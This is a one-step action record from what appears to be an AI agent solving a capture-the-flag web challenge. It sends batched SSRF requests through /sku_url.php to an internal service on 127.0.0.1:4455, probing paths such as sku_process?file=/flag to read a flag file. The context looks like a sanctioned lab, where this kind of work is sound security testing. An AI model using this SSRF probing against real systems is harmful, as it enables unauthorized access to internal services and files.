# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s返回，测试更多可能的文件读取路径和端点变体","directly_call_identifier":"ssrf_4455_creative_paths","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":8,"delay-seconds":0,"https":"auto","max-body-size":4096,"method":"GET","packet":"\u003c|TOOL_PARAM_packet_GCeP|\u003e\nPOST /sku_url.php HTTP/1.1\nHost: 127.0.0.1:8081\nUser-Agent: Mozilla/5.0\nContent-Type: application/x-www-form-urlencoded\nAccept: */*\n\nurl={{PATH}}\n\u003c|TOOL_PARAM_packet_END_GCeP|\u003e","paths":"\u003c|TOOL_PARAM_paths_GCeP|\u003e\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Ffile%3D%2Fflag\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fpath%3D%2Fflag\nhttp%3A%2F%2F127.0.0.1%3A4455%2Ffiles\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fstatic\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fuploads\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fstatus\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fhealth\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fversion\n\u003c|TOOL_PARAM_paths_END_GCeP|\u003e","redirect-times":0,"timeout":10}}
```

